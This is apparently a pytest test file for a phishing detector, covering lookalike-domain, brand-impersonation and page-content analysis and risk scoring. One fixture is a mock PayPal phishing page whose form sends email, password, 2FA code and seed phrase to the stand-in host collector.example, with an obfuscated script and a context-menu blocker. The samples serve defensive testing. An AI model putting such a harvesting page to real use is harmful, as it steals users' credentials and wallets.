from bs4 import BeautifulSoup

from modules.phishing_detector import FEATURE_COLUMNS, PhishingModelService


def service() -> PhishingModelService:
    return object.__new__(PhishingModelService)


def test_url_analysis_detects_lookalike_and_suspicious_tld():
    detector = service()

    analysis = detector._analyze_url(
        'https://secure.paypa1-login.xyz/account/verify?token=%2F%2E%2E%2F',
        'secure.paypa1-login.xyz',
        ['https://secure.paypa1-login.xyz/account/verify'],
    )

    assert analysis['tld'] == 'xyz'
    assert 'paypal' in analysis['lookalike_brands']
    assert {'account', 'verify'}.issubset(set(analysis['path_keywords']))
    assert any('Suspicious or abuse-prone TLD' in signal for signal in analysis['signals'])


def test_canonical_brand_domain_is_not_a_lookalike():
    detector = service()

    analysis = detector._analyze_url('https://facebook.com', 'facebook.com', ['https://facebook.com'])

    assert analysis['lookalike_brands'] == []
    assert not any('lookalike' in signal.lower() for signal in analysis['signals'])
    assert detector._is_canonical_trusted_host('facebook.com')


def test_brand_and_content_analysis_detects_credential_harvesting():
    detector = service()
    soup = BeautifulSoup(
        """
        <html>
          <head><title>PayPal Security Alert</title></head>
          <body oncontextmenu="return false">
            <h1>Your account has been suspended</h1>
            <img src="https://paypal.com/logo.png">
            <form action="https://collector.example/post">
              <input type="hidden" name="session" value="abc">
              <input type="email" name="email">
              <input type="password" name="password">
              <input name="otp" placeholder="2FA code">
              <label>Seed phrase</label>
              <textarea name="seed_phrase"></textarea>
            </form>
            <script>eval(atob("YWxlcnQoMSk="))</script>
          </body>
        </html>
        """,
        'html.parser',
    )

    brand = detector._analyze_brand(soup, 'https://verify-paypal.example/login', 'verify-paypal.example')
    content = detector._analyze_content(soup, 'https://verify-paypal.example/login', 'verify-paypal.example')

    assert 'paypal' in brand['mismatched_brands']
    assert brand['brand_asset_links']
    assert content['password_input_count'] == 1
    assert content['cross_domain_form_count'] == 1
    assert content['sensitive_field_count'] >= 3
    assert content['seed_phrase_hits'] == ['seed phrase']
    assert content['javascript_obfuscation_hits'] >= 2
    assert content['browser_blocker_hits'] >= 1


def test_signal_probability_uses_manual_analysis_over_low_model_features():
    detector = service()
    feature_values = {column: 1 for column in detector.feature_columns} if hasattr(detector, 'feature_columns') else {}
    if not feature_values:
        from modules.phishing_detector import FEATURE_COLUMNS

        feature_values = {column: 1 for column in FEATURE_COLUMNS}

    context = {
        'domain': 'verify-paypal.example',
        'normalized_url': 'https://verify-paypal.example/login',
        'fetch_metrics': {'http_status': 200, 'content_length': 5000, 'title': 'PayPal'},
        'analysis': {
            'categories': {
                'url_domain': {'tld': 'example', 'lookalike_brands': ['paypal']},
                'brand_impersonation': {'mismatched_brands': ['paypal'], 'brand_asset_links': ['https://paypal.com/logo.png']},
                'page_content': {
                    'password_input_count': 1,
                    'cross_domain_form_count': 1,
                    'sensitive_field_count': 3,
                    'seed_phrase_hits': ['seed phrase'],
                    'urgency_hits': ['account has been suspended'],
                    'javascript_obfuscation_hits': 1,
                    'browser_blocker_hits': 1,
                },
                'ssl': {'hostname_matches': True, 'issued_days_ago': 100},
            }
        },
    }

    assert detector._signal_probability(feature_values, context) >= 0.9


def test_free_host_random_deployment_scores_as_likely_phishing():
    detector = service()
    feature_values = {column: 1 for column in FEATURE_COLUMNS}
    feature_values['LongURL'] = -1
    context = {
        'domain': 'accounts-team-support-2pblzyixx12b-397909hbk42.vercel.app',
        'normalized_url': 'https://accounts-team-support-2pblzyixx12b-397909hbk42.vercel.app/page/kjkwewrd3mloila.html',
        'fetch_metrics': {'http_status': 200, 'content_length': 3000, 'title': ''},
        'analysis': {
            'categories': {
                'url_domain': detector._analyze_url(
                    'https://accounts-team-support-2pblzyixx12b-397909hbk42.vercel.app/page/kjkwewrd3mloila.html',
                    'accounts-team-support-2pblzyixx12b-397909hbk42.vercel.app',
                    ['https://accounts-team-support-2pblzyixx12b-397909hbk42.vercel.app/page/kjkwewrd3mloila.html'],
                ),
                'brand_impersonation': {},
                'page_content': {},
                'ssl': {'hostname_matches': True, 'issued_days_ago': 3},
            }
        },
    }

    assert context['analysis']['categories']['url_domain']['subdomain_keywords'] == ['accounts', 'support', 'team']
    assert context['analysis']['categories']['url_domain']['random_subdomain_tokens']
    assert context['analysis']['categories']['url_domain']['random_path_segments']
    assert detector._signal_probability(feature_values, context) >= 0.85


def test_trusted_prediction_short_circuits_to_safe():
    detector = service()
    detector.feature_columns = FEATURE_COLUMNS
    detector.model_name = 'best_model'

    prediction = detector._trusted_prediction(
        'facebook.com',
        'https://facebook.com',
        'facebook.com',
        'facebook.com',
    )

    assert prediction.verdict == 'SAFE'
    assert prediction.final_probability == 0.05
    assert prediction.risk_score == 5.0


def test_conflict_resolution_does_not_drag_down_strong_signals():
    assert PhishingModelService._resolve_final_probability(0.05, 0.9) == 0.9
